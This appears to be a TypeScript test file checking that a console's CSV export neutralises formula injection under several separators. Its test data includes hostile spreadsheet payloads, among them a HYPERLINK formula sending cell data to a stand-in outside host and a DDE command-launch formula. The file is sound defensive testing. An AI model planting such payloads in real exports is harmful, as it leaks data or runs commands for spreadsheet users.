/**
 * The one rule every CSV this console writes goes by (shared/inert-csv.ts).
 *
 * A finding's text was written by the target, so a cell may hold what a spreadsheet
 * would run. The published advice names the characters and says no one method suits
 * every program (OWASP, CSV Injection; ASVS 5.0 1.2.10); quoting alone does not do it,
 * since a program that splits by its own separator keeps only the first cell's quotes.
 * So text that could start a formula is marked, wherever a cell could start.
 *
 * Held here against a model of such a reader (tests/helpers/lenient-csv.ts), under each
 * separator, over the known cases and over many values made of hostile pieces. The mark
 * is told apart from a value that already holds it, so what was recorded can be read
 * back exactly.
 */
import { describe, expect, it } from "vitest";

import { CELL_MAX, MARKS_COLUMN, TEXT_MARK, inertCell, inertCsv } from "@shared/inert-csv";
import { couldRun, hostileValue, lenientRows, seeded, strictRows, withoutMarks } from "./helpers/lenient-csv";

const SEPARATORS = [[",", "a comma"], [";", "a semicolon"], ["\t", "a tab"], ["|", "a bar"]] as const;
const KNOWN = [
  "=1+1", "+1", "-1", "@SUM(1)", "\t=1", "\r=1", "\n=1", "\u0000=1", "\u0000", "  =1", "\u200b=1", "\ufeff@x", '"=1"', "'=1", ' "\'=1',
  "\uff1d1", "\uff0b1", "\uff0d1", "\uff20x", "x;=1+1;y", "x|=1", "x\t=1", "x\n=1", "x\r\n=1", 'x;"=1"', 'x\n"=1', "a;b;-c", "a; \u200b'=1",
  '=HYPERLINK("http://outside-host.example/?"&A1,"open")', "=cmd|'/c calc'!A1", `${TEXT_MARK}=1`, `x;${TEXT_MARK}`, `'[text]=1`, `${TEXT_MARK}${TEXT_MARK}`,
  '","=1', '";"=1', '"\r\n"=1', '",=1,"',
];

/** The file for these rows, and what each reader makes of it. */
const file = (rows: string[][]) => inertCsv(rows[0].map((_, i) => `column ${i + 1}`), rows);

describe("a cell of an exported CSV", () => {
  for (const [separator, name] of SEPARATORS) {
    it(`starts no formula under ${name}, whichever column it is in`, () => {
      for (const value of KNOWN) {
        for (const row of [[value, "x", "y"], ["x", value, "y"], ["x", "y", value], [value, value, value]]) {
          const live = lenientRows(file([row]), separator).flat().filter(couldRun);
          expect(live, JSON.stringify(row)).toEqual([]);
        }
      }
    });
  }

  it("the reader this is held against finds a formula where the rule is not used", () => {
    const quotedOnly = (row: string[]) => `\ufeff${row.map((cell) => `"${cell.replace(/"/g, '""')}"`).join(",")}\r\n`;
    expect(lenientRows(quotedOnly(["=1+1"]), ",").flat().filter(couldRun)).toEqual(["=1+1"]);
    // A quote before the value: marked at the start of the cell alone, a semicolon still makes a live one.
    expect(lenientRows(quotedOnly(["x", "x;=1+1;y"]), ";").flat().filter(couldRun)).toEqual(["=1+1"]);
    expect(lenientRows(quotedOnly(["x", 'x\n"=1'])  , ";").flat().filter(couldRun)).toHaveLength(1);
  });

  it("can be read back exactly, and a value that already holds the mark is told apart", () => {
    for (const value of KNOWN) {
      const [, [first, second, marks]] = strictRows(file([[value, "x"]]));
      expect(withoutMarks(first), JSON.stringify(value)).toBe(value);
      expect(second).toBe("x");
      expect(marks).toBe(String(inertCell(value).marks));
    }
    expect(inertCell("=1").text).toBe(`${TEXT_MARK}=1`);
    expect(inertCell(`${TEXT_MARK}=1`).text).toBe(`${TEXT_MARK}${TEXT_MARK}=1`);
    expect(inertCell("=1").text).not.toBe(inertCell(`${TEXT_MARK}=1`).text);
  });

  it("holds for many values made of hostile pieces: none runs under any separator, and each reads back", () => {
    const random = seeded(20261225);
    for (let batch = 0; batch < 60; batch += 1) {
      const rows = Array.from({ length: 50 }, () => [hostileValue(random), hostileValue(random), hostileValue(random)]);
      const text = file(rows);
      for (const [separator, name] of SEPARATORS) {
        const live = lenientRows(text, separator).flat().filter(couldRun);
        expect(live.map((cell) => JSON.stringify(cell)), `batch ${batch}, ${name}`).toEqual([]);
      }
      const read = strictRows(text).slice(1);
      expect(read.map((row) => row.slice(0, 3).map(withoutMarks)), `batch ${batch}`).toEqual(rows);
      expect(read.map((row) => row[3])).toEqual(rows.map((row) => String(row.reduce((sum, value) => sum + inertCell(value).marks, 0))));
    }
  });

  it("ordinary text, a number and a comma before a dash are not changed", () => {
    for (const value of ["", "SQL injection", "3", "0.5", "a, -b", "a - b", "x=1", "2026-12-25T09:00:00Z", "https://acme.example/login?next=/a&b=c", "it's", 'say "hi"', "a;b|c", "line one\nline two"]) {
      expect(inertCell(value), value).toEqual({ text: value, marks: 0 });
    }
  });

  it("a value longer than a cell is cut and says so, its marks counted in its length", () => {
    const long = inertCell("a".repeat(200_000));
    expect(long.text).toBe(`${"a".repeat(CELL_MAX)} (cut: 32,000 of 200,000 characters; the console holds the rest)`);
    // Each piece needs a mark: the cell still ends short of what a spreadsheet keeps in one, and says how much it kept.
    const marked = inertCell(";=".repeat(16_000));
    expect(marked.text.length).toBeLessThan(32_767);
    const kept = Number(/ \(cut: ([\d,]+) of 32,000 characters; the console holds the rest\)$/.exec(marked.text)![1].replace(/,/g, ""));
    expect(kept).toBeGreaterThan(5_000);
    expect(withoutMarks(marked.text.slice(0, marked.text.lastIndexOf(" (cut: ")))).toBe(";=".repeat(16_000).slice(0, kept));
    // Never half of a character, and nothing said of a value that fits.
    expect(inertCell(`${"a".repeat(CELL_MAX - 1)}\ud83d\ude00`).text).toBe(`${"a".repeat(CELL_MAX - 1)} (cut: 31,999 of 32,001 characters; the console holds the rest)`);
    expect(inertCell("a".repeat(CELL_MAX)).text).toBe("a".repeat(CELL_MAX));
  });
});

describe("the file", () => {
  it("starts with a byte order mark, quotes every cell, ends every record CRLF, and counts the marks in a last column", () => {
    expect(inertCsv(["type", "=column"], [["xss", 'a "b"'], ["=1", "x;=2"]])).toBe(
      `\ufeff"type","${TEXT_MARK}=column","${MARKS_COLUMN}"\r\n"xss","a ""b""","0"\r\n"${TEXT_MARK}=1","x;${TEXT_MARK}=2","2"\r\n`,
    );
    expect(strictRows(inertCsv(["type"], []))).toEqual([["type", MARKS_COLUMN]]);
  });

  it("refuses a row that is not as wide as its columns", () => {
    expect(() => inertCsv(["a", "b"], [["1", "2"], ["1"]])).toThrow(/row 2 has 1 of 2/);
    expect(() => inertCsv(["a"], [["1", "2"]])).toThrow(/row 1 has 2 of 1/);
  });
});
